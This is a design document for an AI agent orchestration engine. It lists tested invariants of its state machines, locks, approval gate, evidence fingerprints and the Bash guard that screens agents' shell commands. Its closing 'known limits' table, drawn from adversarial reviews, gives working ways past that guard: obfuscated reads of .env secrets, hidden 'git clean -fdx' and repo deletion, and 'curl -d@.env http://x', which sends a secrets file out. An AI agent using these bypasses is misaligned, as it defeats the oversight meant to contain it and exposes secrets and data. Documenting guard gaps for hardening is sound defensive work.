# Engine invariants

The rules the AI-EOS engine relies on without stating them, each with where the code relies on it and how it is
checked. Nothing here is a formal proof of the JavaScript. The checks are tests (`tests/unit/invariant-*.test.mjs`)
that drive the shipped code; the status words mean exactly this:

| Status | Meaning |
|---|---|
| **PROVED for model** | Every reachable state of a finite model was enumerated and the invariant holds in all of them. It is a proof for that model only; "Model" says what the model leaves out. |
| **HOLDS up to bound** | Every input up to the stated bound was checked. Inputs beyond the bound were not. |
| **HOLDS on k random cases** | Seeded random inputs (seed 20261205). Evidence, not proof. |
| **COUNTEREXAMPLE** | A concrete trace violates the statement. Kept as a `todo` test (the suite stays green), with the class: **(a)** a real defect, **(b)** the statement was wrong or the engine allows it on purpose; for (b) the corrected statement follows. |
| **FIXED** | A counterexample of an earlier run whose defect is fixed: the trace is now a passing test that asserts the invariant. The status after the fix follows. |
| **NOT CHECKED** | Not checked, with the reason. |
| **KNOWN LIMIT** | A reviewer found a way past the guard that 2.2.0 does not close. Each one is listed with an example; it was already open before 2.2.0. |

How the checks are built:

- `tests/helpers/explore.mjs`: an explicit-state model checker (breadth-first search, state hashing, state and
  depth caps, shortest counterexample trace, dead-end and backward-reachability queries).
- `tests/helpers/engine-model.mjs`: the engine as a model. Each action calls the real command or library function
  (`acquireLock`, `lock release`, `task set`, `storeReport`, `answerItem`, ...) against a temp workspace; a state is
  the content of the record files, which is written back before every action so the search can branch.
  The state key keeps: the workflow state, each task's state, the locks (task, bound agent), the inbox items (status,
  blocks, refusal). It drops timestamps, histories, reports, snapshots and events, so behaviour that depends on those
  is covered only for the first disk state found for each key.
- Bounds of the default run and of the deep run (`AIEOS_DEEP=1`) are given per family. No model interleaves two
  commands: every command runs to its end. Crashes between the steps of one command are family H.
- `verify <T>` in the model sets REPORTED -> VERIFIED directly; the evidence `aieos task done` demands is family D.

## A. State machines

Model: the transition predicates alone (`transitionError`, `taskTransitionError`, `releaseTransitionError`, queried
for every source, target and actor, because the tables in `lib/state.mjs` are private). The preconditions of the
commands that request a transition are not in this model. Complete: workflow 12 states / 57 transitions, task 7 / 21,
release 6 / 12. Tests: `invariant-state-machines.test.mjs`.

| # | Statement | Relied on at | Status |
|---|---|---|---|
| INV-01 | The tables are closed: every accepted target is a declared state. | `lib/state.mjs:101`, `:153`, `:217`; `loadState` validates the stored enum (`lib/state.mjs:84`) | PROVED for model (12x16 targets x 12 actors, 7x10, 6x8) |
| INV-02 | Every workflow state is reachable from DRAFT, every task state from PENDING, every release status from NOT_STARTED. | `lib/state.mjs:19`, `:52`, `:207` | PROVED for model |
| INV-03 | No state is a dead end, and COMPLETED / VERIFIED / VALIDATED is reachable from every state. With all actors this holds. **Without a human**, workflow BLOCKED and FAILED lead only to each other: they are the declared human-only exits (`RESTRICTED`, `lib/state.mjs:35`), and the only states from which COMPLETED is then unreachable. The orchestrator alone reaches only DRAFT, ANALYZING, PLANNING, AWAITING_APPROVAL. No task state and no release status is terminal. | `lib/recovery.mjs:455` (treats BLOCKED, FAILED, COMPLETED as final for the engine), `skills/go/SKILL.md` | PROVED for model |
| INV-04 | Actor rules: COMPLETED is entered only from VERIFYING by `engine:gate`; BLOCKED only by `engine:recovery`, `engine:task` or a human; FAILED only by a human or `engine:state`; READY only by an approval actor (from AWAITING_APPROVAL) or `engine:plan` (from PLANNING); BLOCKED / FAILED are left for a working state only by a human. | `lib/state.mjs:101-123`, `lib/gate.mjs:100` | PROVED for model (12 actor names) |
| INV-05 | Every place that hard-codes state names agrees with the tables: `RUNNABLE_STATES` (`lib/inbox.mjs:34`), `RUNNABLE_WORKFLOW`, `LOCKABLE_TASK`, `ZOMBIE_STATES` (`cmd/lock.mjs:23-27`), `PLAN_ACTIVE` (`lib/policy/paths.mjs:213`), `MANUAL` (`cmd/task.mjs:23`) are subsets of the declared states; the three copies of "the workflow is runnable" are the same set; `LOCKABLE_TASK` is exactly the states with an edge to IN_PROGRESS minus BLOCKED; every literal target of `setWorkflowState` / `setTaskState` / `setReleaseStatus` in `scripts/` and `hooks/scripts/` is declared; every (target, actor) written at a `setWorkflowState` call site is accepted from at least one state; `schemas/workflow-state.schema.json` enumerates exactly the exported lists. | listed files | HOLDS up to bound: literal call sites and the named lists (a regex scan of the sources); a state name built at run time or compared with `===` elsewhere is not scanned |
| INV-06 | Release order: DEPLOYED is entered only from APPROVED and left only to VALIDATED; APPROVED only from AWAITING_APPROVAL or the legacy PREPARED; NOT_STARTED is never re-entered. | `lib/release.mjs:34`, `:43` | PROVED for model |
| INV-07 | Note, not a violation: `transitionError` does not validate the **source** state (`NO_SUCH_STATE -> BLOCKED` is accepted for a human, because the BLOCKED / FAILED short-circuit runs before the table). A stored state is always declared (INV-01 plus the schema), so this is unreachable through the engine. | `lib/state.mjs:104-109` | recorded as a test |

## B. Tasks x locks

Model (default): 2 tasks (`FE-001` depends on `BE-001`), 1 agent instance, no inbox item; commands `lock acquire`,
`lock release`, `lock sweep`, `claim`, a report with each status (completed, partial, blocked, failed), an invalid
report, `task set READY|BLOCKED|PENDING`, `verify`. Complete: 105 states, 892 transitions, depth 9 (189 / 1996 / 10
before the INV-12 fix: a lock no longer survives `task set READY`, so fewer states are reachable).
Deep: 2 agent instances, 1 inbox item, workflow moves (orchestrator: IN_PROGRESS, INTEGRATING, VERIFYING,
AWAITING_APPROVAL; human: approve). Complete: 4896 states, 64385 transitions, depth 13 (10220 / 155939 / 15 before the fixes).
Tests: `invariant-task-locks.test.mjs`.

| # | Statement | Relied on at | Status |
|---|---|---|---|
| INV-10 | At most one lock per task. | `lib/locks.mjs:29` | PROVED for model |
| INV-11 | An IN_PROGRESS task holds a lock: no command (crash-free) leaves IN_PROGRESS without one. | `cmd/lock.mjs:264-271`, `lib/reports.mjs:120-129`, `hooks/scripts/guard-write.mjs` (ownership) | PROVED for model. For crashes see INV-72. |
| INV-12 | A locked task is IN_PROGRESS, or in a zombie state (REPORTED, VERIFIED, FAILED, BLOCKED) until `lock sweep`. | `cmd/lock.mjs:25-27`, `:33`, `cmd/task.mjs` (`task set`), `lib/inbox.mjs` (`unblockTask`) | **FIXED**, now PROVED for model. The counterexample was 2 steps: `lock acquire BE-001 ; task set BE-001 READY` kept the lock on a READY task (and the deep model found `lock acquire ; task set BLOCKED ; inbox park ; decide ok`: the answer moved BLOCKED -> READY with the zombie lock). Fix: `task set` to READY or PENDING releases the lock as `lock release <T>` does (BLOCKED keeps its documented zombie lock), and an answer that frees a task drops its leftover lock. Locked tasks are now seen only in IN_PROGRESS and BLOCKED. |
| INV-12' | A locked task is never REPORTED, VERIFIED or FAILED (a report always releases), and only a manual `task set` takes a locked task out of IN_PROGRESS. | as above | PROVED for model |
| INV-13 | An agent instance is bound to at most one task. | `lib/locks.mjs:95` | PROVED for model |
| INV-14 | The ownership sets of concurrently locked tasks do not overlap. | `lib/locks.mjs:32-36`; `lockOwningPath` returns the first match (`lib/locks.mjs:150`) | PROVED for model (the two plan tasks never overlap, so this only shows no lock is duplicated); plus HOLDS up to bound: 6 glob sets, all 36 ordered pairs, `addLock` refuses exactly when `anyOverlap` reports an overlap. Soundness of `anyOverlap` itself is `glob-overlap-property.test.mjs`. |
| INV-15 | *As first stated:* a task is IN_PROGRESS only while its dependencies are VERIFIED. | `cmd/lock.mjs:320-327`, `markTaskDone` (`cmd/task.mjs`) | **COUNTEREXAMPLE (b)**, 5 steps: `lock acquire BE-001 ; report BE-001 completed ; verify BE-001 ; lock acquire FE-001 ; lock acquire BE-001`. VERIFIED is lockable on purpose (rework), and `task done` re-checks the dependencies before FE-001 can be verified. |
| INV-15' | *Corrected:* a lock is acquired only in a runnable workflow with every dependency VERIFIED. | `cmd/lock.mjs` `acquireLock` | **FIXED**, now PROVED for model for every acquisition, fresh or re-entrant. The counterexample was the re-entrant branch (meant to finish an interrupted acquisition), which set IN_PROGRESS without any precondition. Dependencies, 7 steps: `lock acquire BE-001 ; report BE-001 completed ; verify BE-001 ; lock acquire FE-001 ; lock acquire BE-001 ; task set FE-001 READY ; lock acquire FE-001`. Workflow, 4 steps: `lock acquire BE-001 ; task set BE-001 READY ; state set AWAITING_APPROVAL ; lock acquire BE-001`. Fix: the re-entrant branch checks the same workflow, approval, task-state and dependency preconditions as a fresh one and only skips writing a second lock (and INV-12's fix removes the leftover lock both traces started from). Both traces are now tests that are refused, plus a direct test of a crash-left lock in AWAITING_APPROVAL. |
| INV-16 | No stranded state: no dead end; "every task VERIFIED, no lock held" stays reachable from every state; after any lock release (plain, sweep, report) the task can still change state. | `cmd/lock.mjs:264-274`, `lib/reports.mjs:129` | PROVED for model |
| INV-17 | A refused `lock acquire` changes nothing, with one exception: it first drops the zombie lock of the task it was asked to lock, then may still refuse. | `cmd/lock.mjs:302-303` | PROVED for model (36 such transitions in the default model; 56 before the INV-12 fix) |

## C. Inbox x tasks

Model (default): 1 task, 1 agent instance, 1 inbox item (kind `other`, options `ok | deny`, blocks the task), the
moves "orchestrator: AWAITING_APPROVAL" and "human: approve". The state key also holds each item's `deferred` tasks
(INV-20 fix). Complete: 125 states, 808 transitions, depth 7 (168 / 1272 / 8 before the fixes).
Deep: 2 tasks, 2 agent instances, 2 items, capped at 30000 states (complete under the cap after the fixes; see the deep-run table). Recovery-blocked tasks (`engine:recovery`) are **not** in the model.
Tests: `invariant-inbox-tasks.test.mjs`.

| # | Statement | Relied on at | Status |
|---|---|---|---|
| INV-20 | *As first stated:* a BLOCKED task is held by an open inbox item. | `lib/inbox.mjs` (`parkedTasks`, `applyDeferredAnswers`), `lib/state.mjs` (`setWorkflowState`), `skills/ship/SKILL.md` | **COUNTEREXAMPLE (b)**, 1 step: `task set BE-001 BLOCKED` (a manual block needs no item). Second trace, 3 steps in the model: `inbox park (blocks BE-001) ; decide D-001 ok ; task set BE-001 BLOCKED` (a manual block after the answer; it stays BLOCKED, by design). The third trace, the gap in the automatic path, is **FIXED**: an item answered `ok` while the workflow was outside `RUNNABLE_STATES` (for example AWAITING_APPROVAL) freed nothing, and neither the approval nor `tasks dispatch` re-applied the answer. Now `answerItem` records such tasks on the item (`deferred`, with the length of the task's history) and `setWorkflowState` applies them whenever the workflow enters a runnable state from a non-runnable one: that transition is the one place every path back to work goes through (approval, `state set`, a human leaving BLOCKED). A deferred task goes back to READY only if it is still BLOCKED and has not moved since the answer, no open item holds it, and no answered item that names it refused the work. Checked: in every model state where an answer waits, each transition to a runnable state frees the task; and directly: deny, a second open item, ok + deny, a task moved by hand in between, and the second trace all stay BLOCKED. |
| INV-21 | *Corrected:* no task is stranded in BLOCKED. Every state with a BLOCKED task has a command that moves it: always `task set <T> READY`; additionally `decide <D> ok` while an item that blocks it is open and the workflow is runnable, `lock release <T>` when a non-refusing answered item names it, and the approval when an answer waits for a runnable workflow. | `cmd/task.mjs:23`, `lib/inbox.mjs` (`freeBlockedTasks`), `cmd/lock.mjs:249-257` | PROVED for model. Whether the guard policy lets the orchestrator run `task set` in every mode is not part of this model. |
| INV-22 | Answering never leaves a dangling reference: every `blocks` entry is a plan task, an answered item has an answer and an open one has none, a one-shot grant carries the item's own key and is used at most once, a feature grant named by an item exists and names the item, item ids are unique and an item is answered at most once. | `lib/inbox.mjs:148-181`, `:233` | PROVED for model (kind `other`) + HOLDS up to bound for grants (one permission item per answer option) |
| INV-23 | A refusal never frees a task. | `lib/inbox.mjs:201-206` | PROVED for model |
| INV-24 | No dead end; "every task VERIFIED, no lock held" stays reachable from every state. | — | PROVED for model |

## D. Workflow x tasks, the gate

One real fixture (a git project taken through the shipped commands to a passing gate), then exactly one condition
broken per case and the real `evaluateGate` asked. Bounded by the listed single faults; combinations are not
enumerated. Tests: `invariant-workflow-gate.test.mjs`.

| # | Statement | Relied on at | Status |
|---|---|---|---|
| INV-30 | The gate fails while a planned task is not VERIFIED. | `lib/gate.mjs:32-35` | HOLDS up to bound: all 6 other task states |
| INV-31 | The gate fails when a mandatory check lacks a fresh, genuine PASS. | `lib/gate.mjs:47-76`, `lib/checks.mjs:107`, `:205` | HOLDS up to bound, 10 faults: evidence missing; verdict FAIL / BLOCKED / SKIPPED / NOT APPLICABLE; not recorded by `check run`; no fingerprint; log modified; a file inside the check's `paths` changed; a file outside them changed |
| INV-32 | The gate fails on an OPEN or BLOCKED recovery item, an open blocker finding, a missing or skipped required code review, an invalid config, a required but missing plan approval, a plan that no longer checks. | `lib/gate.mjs:19-44`, `:85-88` | HOLDS up to bound: these 8 faults |
| INV-33 | The gate fails while a settle batch is queued or running; a batch whose worker died is reaped and does not hold it. | `lib/gate.mjs:24`, `lib/settle-batch.mjs:106` | HOLDS up to bound: 3 cases |
| INV-34 | The gate cannot pass with an open blocking inbox item: one whose `blocks` names a planned task, or an open `waiver` question (it holds the whole plan). | `lib/gate.mjs` (`evaluateGate`) | **FIXED** (a decision: the gate did not read `inbox.json`), now HOLDS up to bound: the original trace (1 step from a passing gate: `inbox park`, a `question`, category `security`, blocking the VERIFIED task) now fails with an unmet line naming the item and its `/ai-eos:decide` line; a waiver question with no `blocks` fails; an open item that blocks no task (or only a task outside the plan) and an answered blocking item do not fail it (the first is a note). Still not looked at by `evaluateGate`: the workflow state (only `aieos gate --complete` insists on VERIFYING), a zombie lock, open `major` findings (a note). |
| INV-35 | *As first stated:* the workflow is not COMPLETED while a task is not VERIFIED. | `lib/gate.mjs:100`, `cmd/archive.mjs:16-27`, `hooks/scripts/stop.mjs` | **COUNTEREXAMPLE (b)**, 2 steps: `gate --complete ; task set BE-001 BLOCKED` gives COMPLETED with a BLOCKED task. `task set` has no workflow precondition. *Corrected and holding:* COMPLETED is **entered** only through the passing gate (INV-04, INV-30), and a stale COMPLETED is caught where it is used: the gate fails again and `archive` refuses (asserted in the same test). |

## E. Evidence freshness

The fingerprint's input space is unbounded: bounded and random evidence only. The tracked set: in a git repository
every tracked or untracked non-ignored file outside the root `engineering/`; without git the walk in
`lib/fingerprint.mjs` (no top-level dot or build directories, no artifact extensions). Tests:
`invariant-freshness.test.mjs`.

| # | Statement | Relied on at | Status |
|---|---|---|---|
| INV-40 | Monotonic: after a write to a tracked file, earlier evidence is not fresh (`freshness()` is null), and undoing the write restores it. | `lib/checks.mjs:107`, `lib/gate.mjs:52` | HOLDS up to bound: 8 kinds of single write (edit, append, empty, delete, add, add empty, move, swap) on a 3-file tree; git (uncommitted and committed base) and no git |
| INV-41 | A commit alone does not change the fingerprint (stage, commit, amend, empty commit, another branch at the same tree); committing a change keeps the fingerprint the change already had. | `lib/fingerprint.mjs:52` (HEAD is not hashed) | HOLDS up to bound: the listed operations |
| INV-42 | Fingerprint equal => contents equal for the tracked set. | `lib/fingerprint.mjs` (`hashFiles`, `entriesHash`) | HOLDS up to bound: every tree over 3 names x {absent, "", "x"} in git (27 trees) and x {absent, "", "x", "y", "x\n"} without git (125 trees); HOLDS on 40 random tree pairs without NUL bytes (2000 in the deep run) and on 40 random no-git tree pairs whose names and contents hold NUL bytes and the framing characters (1000 in the deep run). **FIXED** (no git): `{a: "x\0b\0y"}` and `{a: "x", b: "y"}` had the same fingerprint, full and path-scoped, because `hashFiles` framed each entry as `\0name\0content` with no length; each entry is now framed with the byte lengths of its name and content (no-git fingerprints changed once; the git fingerprint is unchanged, pinned in a test). **COUNTEREXAMPLE (b)**, git with `* text=auto` or another clean filter: the LF and CRLF versions of a file have the same fingerprint, because git hashes the normalised blob; a CRLF rewrite of a committed file leaves evidence fresh. *Corrected:* equal fingerprint => equal content **as git stores it**. |
| INV-43 | What the fingerprint leaves out on purpose (writes that keep evidence fresh): the root `engineering/`, git-ignored files, the executable bit; without git also top-level build / dot directories and artifact extensions. A nested `engineering/` or `build/` is source. | `lib/fingerprint.mjs:14-20`, `:39` | HOLDS up to bound: the listed cases |
| INV-44 | Scoped fingerprints: `include` changes exactly with the included files, `exclude` ignores exactly the excluded ones; with neither it equals the full fingerprint. | `lib/fingerprint.mjs:133-155` | HOLDS up to bound: one tree, three writes, git and no git |
| INV-45 | The fingerprint is deterministic and independent of creation order and directory. | — | HOLDS up to bound: 2 trees per mode |

## F. Guard policy

Decisions are four-valued: `deny`, `ask`, `null` (no opinion: Claude Code's own permissions apply), `allow`.
Corpus: 60 fixed commands + 22 command heads x 12 targets = 324 commands, x 3 actors (main session, an implementation
agent, a read-only agent) x 3 auto-allow modes (`engine`, `listed`, `all`) = 2916 decisions. Wrapper checks run on
93 of the commands x 2 actors x mode `all` by default and on the whole product in the deep run, with 27 wrappers (12
harmless, 15 extended).
Tests: `invariant-guard.test.mjs`.

| # | Statement | Relied on at | Status |
|---|---|---|---|
| INV-50 | Deterministic and total: every input yields one of the four decisions and never throws. | `hooks/scripts/guard-bash.mjs`, `lib/policy/commands.mjs`, `lib/glob.mjs` (`globToRegExp`) | Deterministic: HOLDS up to bound (corpus). Total: HOLDS up to bound for the corpus, its wrapped forms, non-string input, and bounded inputs of `writeDecision` / `readDecision` / `mcpDecision`; HOLDS on 1200 seeded random token strings (20000 in the deep run), "{" included. **FIXED**: 6 of the 1200 strings threw (136 of 20000); minimal `rm a{` (also `cat ~{`, `echo x > a{b`, `cat "a{"`): a target with an unbalanced `{` reached `globToRegExp` and threw "Invalid regular expression", and the `guard-bash` hook exited 1 instead of deciding (blocked, fail-closed). Now an unbalanced `{` and a `[...]` class the regex engine rejects are literal text, and a pattern that still does not compile matches literally; the minimal forms decide for every actor and mode, and the hook exits 0 with a decision (`tests/hooks/contract.test.mjs`). |
| INV-51 | A harmless prefix or suffix never turns a deny or ask into something weaker; nor does a wrapper word in front (`command`, `builtin`, `exec`, `nohup`, `time [-p]`, `env NAME=value`, `NAME=value`, alone or nested). | `lib/shell.mjs` (`unwrap`, `via`), `lib/policy/commands.mjs` (xargs rule) | HOLDS up to bound for 12 wrappers that change neither the command nor the directory (leading / trailing whitespace, tab, newlines, `cd . &&`, `cd ./ &&`, `cd <root> &&`, `cd src && cd .. &&`, `true &&`, `&& true`, trailing `;`, `: ;`): 1452 (deny or ask, wrapper) pairs by default. `cd src &&` is not harmless (it changes what a relative path means) and is not in the set. HOLDS up to bound for the 15 extended wrappers (`( )`, `{ ; }`, `# comment`, `command`, `FOO=1`, `time`, `nohup`, `\|\| true`, `echo start;`, `builtin`, `exec`, `time -p`, `env FOO=1`, `nohup command time`, `FOO=1 env BAR=2 exec`) on the sample, and on the whole product in the deep run. **FIXED**: `xargs rm < list` is ask (main session) / deny (subagent), while `command xargs rm < list` (also `FOO=1 …`, `time …`, `nohup …`) was `allow` under `auto_allow: "all"` and no opinion otherwise, because the xargs rule looked for `xargs` only as the first word of the segment text. `unwrap` now lists every wrapper word it strips (`via`) and the rule uses it; the trace is a test for every prefix x mode x actor. |
| INV-52 | Never-allow categories stay never-allow: for all 21 categories of `NEVER_CATEGORIES` ∪ `NEVER_TAGS`, alone, with a `:detail` suffix, or mixed with an allowed concern, `applyAutopilot` under a valid approved envelope returns the ask untouched even with a matching one-shot grant and a feature grant on record, and parks nothing; `applyConcernPolicy` never hands such an ask to the classifier (exhaustive over tag sets of size 1 and 2); in the corpus a command that carries a never category asks or denies in every mode and for every actor; `NEVER_TAGS` ⊆ `NEVER_CATEGORIES`. | `lib/guardctx.mjs:209`, `:390`, `:178`, `lib/autopilot.mjs:27` | HOLDS up to bound (as listed; one envelope, one workspace). The control case (an in-envelope off-plan change is allowed by the same harness) shows the check is not vacuous. |
| INV-53 | Auto-allow modes only turn "no opinion" into allow: a deny or ask in `engine` mode is the same in `listed` and `all`; an allow carries no ask category; in `engine` mode an allow goes only to commands made of aieos invocations. Note: a bare `cd <dir>` is also allowed as "AI-EOS engine command" (it runs nothing). | `lib/policy/commands.mjs:1618-1632` | HOLDS up to bound (corpus) |

## G. Idempotence

Each command is run twice on one workspace in which it has something to do; every file under `engineering/` is
compared byte for byte after the first and after the second run (events included). One workspace per command.
Tests: `invariant-idempotence.test.mjs`.

| # | Statement | Relied on at | Status |
|---|---|---|---|
| INV-60 | `init` twice equals once. | `lib/init.mjs:22` | HOLDS up to bound (1 workspace) |
| INV-61 | `lock sweep` twice equals once. | `cmd/lock.mjs:33` | HOLDS up to bound |
| INV-62 | `lock release --stale` and `lock release <T>` twice equal once. | `cmd/lock.mjs:149`, `:264` | HOLDS up to bound |
| INV-63 | `resume --apply` twice equals once. | `lib/resume.mjs:235` | HOLDS up to bound |
| INV-64 | `reconcileRecovery` and `autopilot propose` twice equal once. | `lib/recovery.mjs:180`, `lib/autopilot.mjs:503` | HOLDS up to bound |
| INV-65 | `archive` twice equals once. | `lib/archive.mjs:127`, `cmd/archive.mjs:16` | For a COMPLETED workflow: HOLDS up to bound (the second run is refused, "DRAFT, not COMPLETED", and changes nothing). **COUNTEREXAMPLE (b)** with `--force`: the second `archive --force --reason …` archives the fresh, empty DRAFT workflow as a second archive directory and issues a third workflow id. `--force` is the developer's explicit override; *corrected:* archive is idempotent without `--force`. An interrupted archive re-run is `crash-safety.test.mjs` (G7). |
| INV-66 | State moves: repeating the same release move gives the status of doing it once (6x6 pairs: 12 accepted moves, 5 of them, into AWAITING_APPROVAL, repeatable; the others are refused the second time and nothing changes); repeating a workflow or task move to the current state writes no history entry. | `lib/state.mjs:225`, `:128`, `:161` | PROVED for model (release, exhaustive) + HOLDS up to bound (one workflow and one task move) |

Not checked for idempotence: `analyze merge` and `notify` setup (documented as idempotent in the skills; they need
analyst fragments / notification channels that these fixtures do not build).

## H. Persistence

Tests: `invariant-persistence.test.mjs`; the per-state schema check runs inside the family C exploration.

| # | Statement | Relied on at | Status |
|---|---|---|---|
| INV-70 | Every JSON record the engine writes validates against its schema: `state.json` (and `.bak`), `tasks.json`, `ai-eos.config.json`, `evidence/EV-*.json`, `approvals.json`, the stored agent report. | `lib/state.mjs:93`, `lib/plan.mjs:34`, `lib/checks.mjs:241`, `cmd/doctor.mjs:56` | HOLDS up to bound: two real fixtures (a passing gate; an approved autopilot envelope); `state.json` and `tasks.json` in every state of the family C model. `locks.json`, `inbox.json`, `recovery.json`, `findings.json`, `review.json`, `touched.json`, settle batches and reservations have **no schema** in `schemas/`: NOT CHECKED beyond "parses as JSON" in every model state. |
| INV-71 | The schemas admit every field the code reads. | `lib/config.mjs:109` | **FIXED** for `review_required`: `reviewRequired()` honours `review_required: true` on a plan task or its state entry (and `config.schema.json` describes it), but `task.schema.json` and `workflow-state.schema.json` rejected the property, so `plan check` refused such a plan. Both schemas now accept it as a boolean (and reject a non-boolean). Only this one field was looked at; a general field-by-field comparison of code and schemas is NOT CHECKED. |
| INV-72 | *As first stated:* a crash between the two steps of a two-file update leaves a state `aieos doctor` detects. | `cmd/doctor.mjs:70` | **COUNTEREXAMPLE (b)** for every cross-file window tried (doctor reports nothing): (1) acquire, lock written, task still PENDING; (2) acquire, task IN_PROGRESS, workflow still READY; (3) report, task REPORTED, lock still held; (4) release, lock removed, task still IN_PROGRESS; (5) decide, item answered, task still BLOCKED. Doctor checks each file on its own (JSON, schema, version, stale `.lock` / `.tmp`, dead settle workers). *Corrected and holding for these windows:* each one converges through a documented command: (1) `lock acquire` again, (3) `lock sweep` (or the next dispatch), (4) `resume --apply` (`resume` lists it as `tasks_in_progress_unlocked`; `lock release`, `lock acquire` and `lock sweep` do **not** repair it), (5) `lock release <T>`; (2) is left as it is (READY is a runnable state) until the next dispatch or `state set`. A crash **inside** one file write is detected: a corrupt `state.json` gives `json-parse`, a leftover lock file `stale-lock`, and `doctor --repair` restores from `state.json.bak`. |

Bound of INV-72: one crash per command, one task, the crash placed between two library calls of the same process.
Not enumerated: crashes inside `acquireLock` before the lock (snapshot, speculative record, integration base),
windows in recovery (`crash-safety.test.mjs` G5, G6 cover those), settle batches, archive (G7), and two processes
interleaving (the per-file locks in `lib/io.mjs` serialise single-file updates; nothing serialises a multi-file one).

## Counterexamples by class

(a) defects, all fixed (each former `todo` test is a passing test with the same trace):

| Invariant | Shortest trace | Effect before the fix | Fix |
|---|---|---|---|
| INV-12 | `lock acquire T ; task set T READY` | a lock survived on a READY (or PENDING) task; only `lock release T` or the stale rule cleared it | `task set` READY/PENDING releases the lock; an inbox answer that frees a task drops its zombie lock |
| INV-15' | `lock acquire T ; task set T READY ; state set AWAITING_APPROVAL ; lock acquire T` | the re-entrant branch of `lock acquire` started a task without the workflow, approval or dependency checks | the re-entrant branch checks the same preconditions as a fresh acquisition |
| INV-42 | no git: `{a: "x\0b\0y"}` vs `{a: "x", b: "y"}` | two different trees, one fingerprint | length-framed entries in the no-git hash |
| INV-50 | `rm a{` | `evaluateCommand` threw; the hook errored instead of deciding (blocked, fail-closed) | an unbalanced brace / invalid class is literal; compiling never throws |
| INV-51 | `command xargs rm < list` | a deny / ask became allow / no opinion | the xargs rule sees every stripped wrapper word |
| INV-71 | a plan task with `review_required: true` | the documented flag was rejected by the schema | both schemas accept it |

(b) statement corrected: INV-15 (a VERIFIED dependency may be re-opened), INV-20 (a manual block needs no item; an
answer given outside a runnable workflow is applied when the workflow is runnable again, a change decided after the
first run), INV-34 (the gate now reads the inbox, a change decided after the first run), INV-35 (COMPLETED is
checked when entered and when used, not continuously), INV-42 (git content identity, not bytes on disk), INV-65
(`archive --force`), INV-72 (doctor checks files one by one; cross-file states converge through commands).

Left as they are on purpose: four `todo` tests, INV-35 (`task set` after COMPLETED), INV-42 (git text
normalisation), INV-65 (`archive --force` twice), INV-72 (doctor and cross-file crash states); and two documented
behaviours, the BLOCKED zombie lock (INV-12: a `task set BLOCKED` keeps the lock until `lock sweep`) and INV-15 (a
VERIFIED task re-locked for rework, a passing counterexample test).

## Speed bounds (`AIEOS_PERF=1`)

The wall-clock limits on hostile inputs (the guard: 300 ms per input and 1500 ms at 100 KB with linear growth; redaction:
1 s per 1 MB; the Swarm safety hook: 500 ms) apply with `AIEOS_PERF=1`, on a quiet machine. Shared CI runners are 3 to
10 times slower and vary per input, so a default run still judges every one of those inputs and checks its decision,
with only a 10 s hang guard (`tests/helpers/perf.mjs`).

## Deep run (`AIEOS_DEEP=1`)

After the fixes, `AIEOS_DEEP=1 node --test` on the guard, task-locks, inbox-tasks and freshness files: 0 failures,
one `todo` among them (INV-42, git text normalisation), no new counterexample. (The first run, before the fixes: the
13 `todo` counterexamples of the table above.)

| Family | Deep bounds | Explored | Result |
|---|---|---|---|
| B tasks x locks | 2 tasks, 2 agent instances, 1 inbox item, workflow moves | 4896 states, 64385 transitions, depth 13, **complete** (10220 / 155939 / 15 before the fixes) | INV-10, 11, 12, 12', 13, 14, 15', 16, 17 hold in every state; INV-15 strict keeps its (b) counterexample (rework) |
| C inbox x tasks | 2 tasks, 2 agent instances, 2 inbox items, workflow moves | 26932 states, 364437 transitions, depth 15, **complete** under the 30000-state cap (the first run hit the cap at 30000 / 403389 / 12) | INV-21, 22, 23, 24 and the schema check hold in every state; INV-20: every transition to a runnable state frees a task whose answer waits for it |
| E freshness | 2000 random tree pairs (no git, no NUL bytes) + 1000 random no-git pairs with NUL bytes and framing characters | — | INV-42 holds on them |
| F guard | 324 commands x 3 actors x 3 modes x 27 wrappers = 78732 wrapped forms; 20000 random strings | 25236 (deny or ask, harmless wrapper) pairs | INV-51 holds for the 12 harmless and the 15 extended wrappers; no random string throws (INV-50; 136 of 20000 threw before the fix) |

Default run for comparison: B 105 states / 892 transitions / depth 9 (complete), C 125 / 808 / depth 7 (complete),
guard 5022 wrapped forms, 1452 pairs, 1200 random strings (none throws; 6 did before the fix).
The default models run to completion everywhere; a memory-backed temp directory (`/dev/shm`) only makes them faster.

## Guard: known limits (2.2.0)

The 2.2.0 Bash guard follows one rule: anything it cannot fully understand is unknown, so it asks the main session
and denies agents. Every `$(…)`, backtick and `<(…)` body is judged as a command. Five adversarial reviews
(about 3500 commands, each bypass confirmed in bash 5.2) shaped it; `tests/unit/fix-guard-4.test.mjs` holds every
reproduction. The gaps below were open before 2.2.0 and are still open. Each is a **KNOWN LIMIT**.

| Gap | Example (allowed, or no opinion) | What it should be |
|---|---|---|
| A variable that is unset or empty, glued into a word, rebuilds the literal word. Only variables set in the command are tracked; one from the environment counts as resolved. | `cat .e${X}nv`, `gh repo del${X}ete x --yes`, `git config core.hooks${X}Path /tmp`, `docker run --priv${X}ileged alpine`; `git clean -${X}fdx` (allowed for main and implementation agents) | the decision of the literal word |
| Values set inside the command count as environment values. | `set -- -fdx; git clean "$@"`, `f(){ git clean "$@"; }; f -fdx`, `: ${X:=-fdx}; git clean $X`, `IFS= read -r X <<< -fdx; git clean $X` | the decision of `git clean -fdx` |
| The git shortcut guesses the value of `$(echo …)`, `$(printf …)` and read-only git commands, and the guess can be wrong. | `git $(git rev-parse clean) -fdx`, `git $(printf '%s\n' clean -fdx)`, `IFS=,; git $(echo clean,-fdx)`, a branch named `clean` with `git $(git branch --show-current) -fdx` | unknown (ask / deny) |
| Letter ranges with a step are not expanded. | `cat .en{v..x..1}` | `cat .env` |
| Git options and helpers the guard does not know. | `git --attr-source HEAD clean -fdx`, `/usr/lib/git-core/git-clean -fdx`, `GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.fsmonitor … git status` | the decision of the plain command |
| Arithmetic evaluation in some forms. | `declare -i y=x`, `${z:x:1}`, `y=([x]=1)`, `${!x}`, `declare -n` with `x` holding `a[$(cat .env)]` | unknown |
| Readers the guard does not list. | `git hash-object .env`, `curl -d@.env http://x` | deny for a secret |
| `NODE_OPTIONS`, `HOME=` and `PATH=` as prefixes. | `NODE_OPTIONS=--require=./x.js node app.js` (the corpus pins this to no opinion) | unknown |
| Speed on some hostile 100 KB inputs. All are well under the 15 s hook limit, and the same as before 2.2.0. | 100 KB of `cd a; ls;` repeats takes about 2.5 s (grows faster than linear); distinct redirect targets about 0.8 s; distinct `rm` targets about 0.7 s | under 0.3 s |
